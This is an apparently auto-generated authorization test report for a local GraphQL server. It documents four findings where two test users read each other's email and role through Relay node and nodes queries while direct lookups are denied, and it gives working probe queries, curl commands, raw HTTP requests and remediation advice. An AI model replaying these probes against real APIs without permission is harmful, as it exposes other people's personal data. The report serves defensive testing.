# GQLStrike authz report

- Generated: 2026-12-06T21:43:25.099957+00:00
- Tool: GQLStrike 0.2.0 (authz)
- Target: `http://127.0.0.1:4000/graphql`
- Identities: alice, bob
- Paths discovered: 8 (cross-testable: 7)

> Authorized testing only. Use only on systems you own or have explicit written permission to assess.

## Summary

- Findings: **4** authorization leak(s)
  - bopla: 4

## Findings

### [HIGH] BOPLA: bob reads alice's User via node path `node:User`

- ID: `847b7b6dee91`
- Category: `bopla` / API3:2023 — Broken Object Property Level Authorization
- Confidence: high · CVSS-like: 7.1
- Path: `node:User` (node)
- Object: type=`User` id=`1`
- Sensitive fields: `email`, `role`

Identity `bob` obtained data belonging to `alice` (id=1, type=User) through path `node:User`. Outcome=LEAK_FIELD. Sensitive fields: email, role. Notes: sensitive fields via alternate path while direct denied.

#### Evidence

**Phase `attacker-cross`** — identity `bob` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "2",
  "id_0": "VXNlcjox",
  "id_1": "VXNlcjox",
  "id_2": "1"
}
```

Response (truncated):

```json
{"data": {"control": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}, "p0_node_User": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}, "p1_nodes_User": [{"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}], "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"2\",\"id_0\":\"VXNlcjox\",\"id_1\":\"VXNlcjox\",\"id_2\":\"1\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "2",
    "id_0": "VXNlcjox",
    "id_1": "VXNlcjox",
    "id_2": "1"
  }
}
```

**Phase `victim-baseline`** — identity `alice` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_0: ID!) {
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
}
```

Variables:

```json
{
  "id_0": "VXNlcjox"
}
```

Response (truncated):

```json
{"data": {"p0_node_User": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}}}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_0: ID!) {\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n}\",\"variables\":{\"id_0\":\"VXNlcjox\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 179

{
  "query": "query AuthzProbe($id_0: ID!) {\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n}",
  "variables": {
    "id_0": "VXNlcjox"
  }
}
```

**Phase `anonymous`** — identity `anon` — HTTP 200

Request headers (masked):

```json
{}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "2",
  "id_0": "VXNlcjox",
  "id_1": "VXNlcjox",
  "id_2": "1"
}
```

Response (truncated):

```json
{"data": {"control": null, "p0_node_User": null, "p1_nodes_User": null, "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["control"]}, {"message": "Forbidden", "path": ["p0_node_User"]}, {"message": "Forbidden", "path": ["p1_nodes_User"]}, {"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"2\",\"id_0\":\"VXNlcjox\",\"id_1\":\"VXNlcjox\",\"id_2\":\"1\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "2",
    "id_0": "VXNlcjox",
    "id_1": "VXNlcjox",
    "id_2": "1"
  }
}
```

#### Remediation

Enforce authorization in the business logic layer for every resolver that returns this type, including Relay node/nodes and nested fields. Do not rely on a single named query path.

### [HIGH] BOPLA: bob reads alice's User via nodes path `nodes:User`

- ID: `6baa0b0a7e25`
- Category: `bopla` / API3:2023 — Broken Object Property Level Authorization
- Confidence: high · CVSS-like: 7.1
- Path: `nodes:User` (nodes)
- Object: type=`User` id=`1`
- Sensitive fields: `email`, `role`

Identity `bob` obtained data belonging to `alice` (id=1, type=User) through path `nodes:User`. Outcome=LEAK_FIELD. Sensitive fields: email, role. Notes: sensitive fields via alternate path while direct denied.

#### Evidence

**Phase `attacker-cross`** — identity `bob` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "2",
  "id_0": "VXNlcjox",
  "id_1": "VXNlcjox",
  "id_2": "1"
}
```

Response (truncated):

```json
{"data": {"control": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}, "p0_node_User": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}, "p1_nodes_User": [{"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}], "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"2\",\"id_0\":\"VXNlcjox\",\"id_1\":\"VXNlcjox\",\"id_2\":\"1\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "2",
    "id_0": "VXNlcjox",
    "id_1": "VXNlcjox",
    "id_2": "1"
  }
}
```

**Phase `victim-baseline`** — identity `alice` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_0: ID!) {
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
}
```

Variables:

```json
{
  "id_0": "VXNlcjox"
}
```

Response (truncated):

```json
{"data": {"p0_node_User": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}}}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_0: ID!) {\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n}\",\"variables\":{\"id_0\":\"VXNlcjox\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 179

{
  "query": "query AuthzProbe($id_0: ID!) {\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n}",
  "variables": {
    "id_0": "VXNlcjox"
  }
}
```

**Phase `anonymous`** — identity `anon` — HTTP 200

Request headers (masked):

```json
{}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "2",
  "id_0": "VXNlcjox",
  "id_1": "VXNlcjox",
  "id_2": "1"
}
```

Response (truncated):

```json
{"data": {"control": null, "p0_node_User": null, "p1_nodes_User": null, "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["control"]}, {"message": "Forbidden", "path": ["p0_node_User"]}, {"message": "Forbidden", "path": ["p1_nodes_User"]}, {"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"2\",\"id_0\":\"VXNlcjox\",\"id_1\":\"VXNlcjox\",\"id_2\":\"1\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "2",
    "id_0": "VXNlcjox",
    "id_1": "VXNlcjox",
    "id_2": "1"
  }
}
```

#### Remediation

Enforce authorization in the business logic layer for every resolver that returns this type, including Relay node/nodes and nested fields. Do not rely on a single named query path.

### [HIGH] BOPLA: alice reads bob's User via node path `node:User`

- ID: `a6dbf208ba2f`
- Category: `bopla` / API3:2023 — Broken Object Property Level Authorization
- Confidence: high · CVSS-like: 7.1
- Path: `node:User` (node)
- Object: type=`User` id=`2`
- Sensitive fields: `email`, `role`

Identity `alice` obtained data belonging to `bob` (id=2, type=User) through path `node:User`. Outcome=LEAK_FIELD. Sensitive fields: email, role. Notes: sensitive fields via alternate path while direct denied.

#### Evidence

**Phase `attacker-cross`** — identity `alice` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "1",
  "id_0": "VXNlcjoy",
  "id_1": "VXNlcjoy",
  "id_2": "2"
}
```

Response (truncated):

```json
{"data": {"control": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}, "p0_node_User": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}, "p1_nodes_User": [{"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}], "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"1\",\"id_0\":\"VXNlcjoy\",\"id_1\":\"VXNlcjoy\",\"id_2\":\"2\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "1",
    "id_0": "VXNlcjoy",
    "id_1": "VXNlcjoy",
    "id_2": "2"
  }
}
```

**Phase `victim-baseline`** — identity `bob` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_0: ID!) {
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
}
```

Variables:

```json
{
  "id_0": "VXNlcjoy"
}
```

Response (truncated):

```json
{"data": {"p0_node_User": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}}}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_0: ID!) {\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n}\",\"variables\":{\"id_0\":\"VXNlcjoy\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 179

{
  "query": "query AuthzProbe($id_0: ID!) {\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n}",
  "variables": {
    "id_0": "VXNlcjoy"
  }
}
```

**Phase `anonymous`** — identity `anon` — HTTP 200

Request headers (masked):

```json
{}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "1",
  "id_0": "VXNlcjoy",
  "id_1": "VXNlcjoy",
  "id_2": "2"
}
```

Response (truncated):

```json
{"data": {"control": null, "p0_node_User": null, "p1_nodes_User": null, "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["control"]}, {"message": "Forbidden", "path": ["p0_node_User"]}, {"message": "Forbidden", "path": ["p1_nodes_User"]}, {"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"1\",\"id_0\":\"VXNlcjoy\",\"id_1\":\"VXNlcjoy\",\"id_2\":\"2\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "1",
    "id_0": "VXNlcjoy",
    "id_1": "VXNlcjoy",
    "id_2": "2"
  }
}
```

#### Remediation

Enforce authorization in the business logic layer for every resolver that returns this type, including Relay node/nodes and nested fields. Do not rely on a single named query path.

### [HIGH] BOPLA: alice reads bob's User via nodes path `nodes:User`

- ID: `acee352165f3`
- Category: `bopla` / API3:2023 — Broken Object Property Level Authorization
- Confidence: high · CVSS-like: 7.1
- Path: `nodes:User` (nodes)
- Object: type=`User` id=`2`
- Sensitive fields: `email`, `role`

Identity `alice` obtained data belonging to `bob` (id=2, type=User) through path `nodes:User`. Outcome=LEAK_FIELD. Sensitive fields: email, role. Notes: sensitive fields via alternate path while direct denied.

#### Evidence

**Phase `attacker-cross`** — identity `alice` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "1",
  "id_0": "VXNlcjoy",
  "id_1": "VXNlcjoy",
  "id_2": "2"
}
```

Response (truncated):

```json
{"data": {"control": {"id": "1", "__typename": "User", "email": "alice@example.com", "role": "user", "orgId": "10"}, "p0_node_User": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}, "p1_nodes_User": [{"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}], "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"1\",\"id_0\":\"VXNlcjoy\",\"id_1\":\"VXNlcjoy\",\"id_2\":\"2\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "1",
    "id_0": "VXNlcjoy",
    "id_1": "VXNlcjoy",
    "id_2": "2"
  }
}
```

**Phase `victim-baseline`** — identity `bob` — HTTP 200

Request headers (masked):

```json
{
  "Authorization": "Bearer toke\u2026[REDACTED]"
}
```

Query:

```graphql
query AuthzProbe($id_0: ID!) {
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
}
```

Variables:

```json
{
  "id_0": "VXNlcjoy"
}
```

Response (truncated):

```json
{"data": {"p0_node_User": {"id": "2", "__typename": "User", "email": "bob@example.com", "role": "user", "orgId": "10"}}}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Authorization: Bearer toke\u2026[REDACTED]" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_0: ID!) {\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n}\",\"variables\":{\"id_0\":\"VXNlcjoy\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Authorization: Bearer toke…[REDACTED]
Content-Length: 179

{
  "query": "query AuthzProbe($id_0: ID!) {\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n}",
  "variables": {
    "id_0": "VXNlcjoy"
  }
}
```

**Phase `anonymous`** — identity `anon` — HTTP 200

Request headers (masked):

```json
{}
```

Query:

```graphql
query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {
  control: user(id: $id_control) { id __typename email role orgId }
  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }
  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }
  p2_direct_User: user(id: $id_2) { id __typename email role orgId }
}
```

Variables:

```json
{
  "id_control": "1",
  "id_0": "VXNlcjoy",
  "id_1": "VXNlcjoy",
  "id_2": "2"
}
```

Response (truncated):

```json
{"data": {"control": null, "p0_node_User": null, "p1_nodes_User": null, "p2_direct_User": null}, "errors": [{"message": "Forbidden", "path": ["control"]}, {"message": "Forbidden", "path": ["p0_node_User"]}, {"message": "Forbidden", "path": ["p1_nodes_User"]}, {"message": "Forbidden", "path": ["p2_direct_User"]}]}
```

curl (masked):

```bash
curl -sS -X POST "http://127.0.0.1:4000/graphql" -H "Content-Type: application/json" -d "{\"query\":\"query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\\n  control: user(id: $id_control) { id __typename email role orgId }\\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\\n}\",\"variables\":{\"id_control\":\"1\",\"id_0\":\"VXNlcjoy\",\"id_1\":\"VXNlcjoy\",\"id_2\":\"2\"}}"
```

Raw HTTP (masked, Burp-importable):

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:4000
Content-Type: application/json
Content-Length: 513

{
  "query": "query AuthzProbe($id_control: ID!, $id_0: ID!, $id_1: ID!, $id_2: ID!) {\n  control: user(id: $id_control) { id __typename email role orgId }\n  p0_node_User: node(id: $id_0) { ... on User { id __typename email role orgId } }\n  p1_nodes_User: nodes(ids: [$id_1]) { ... on User { id __typename email role orgId } }\n  p2_direct_User: user(id: $id_2) { id __typename email role orgId }\n}",
  "variables": {
    "id_control": "1",
    "id_0": "VXNlcjoy",
    "id_1": "VXNlcjoy",
    "id_2": "2"
  }
}
```

#### Remediation

Enforce authorization in the business logic layer for every resolver that returns this type, including Relay node/nodes and nested fields. Do not rely on a single named query path.

## Coverage gaps

The following were **not fully tested**. An empty findings list does not mean the API is free of authorization bugs.

- `paths`: No cross-testable paths for type Org
- `paths`: No cross-testable paths for type Org

## Path inventory

- `node:User` (node) → `User`
- `node:Organization` (node) → `Organization`
- `nodes:User` (nodes) → `User`
- `nodes:Organization` (nodes) → `Organization`
- `direct:user:User` (direct) → `User`
- `direct:organization:Organization` (direct) → `Organization`
- `list:users:User` (list) → `User`
- `nested:organization/members/User` (nested) → `User`
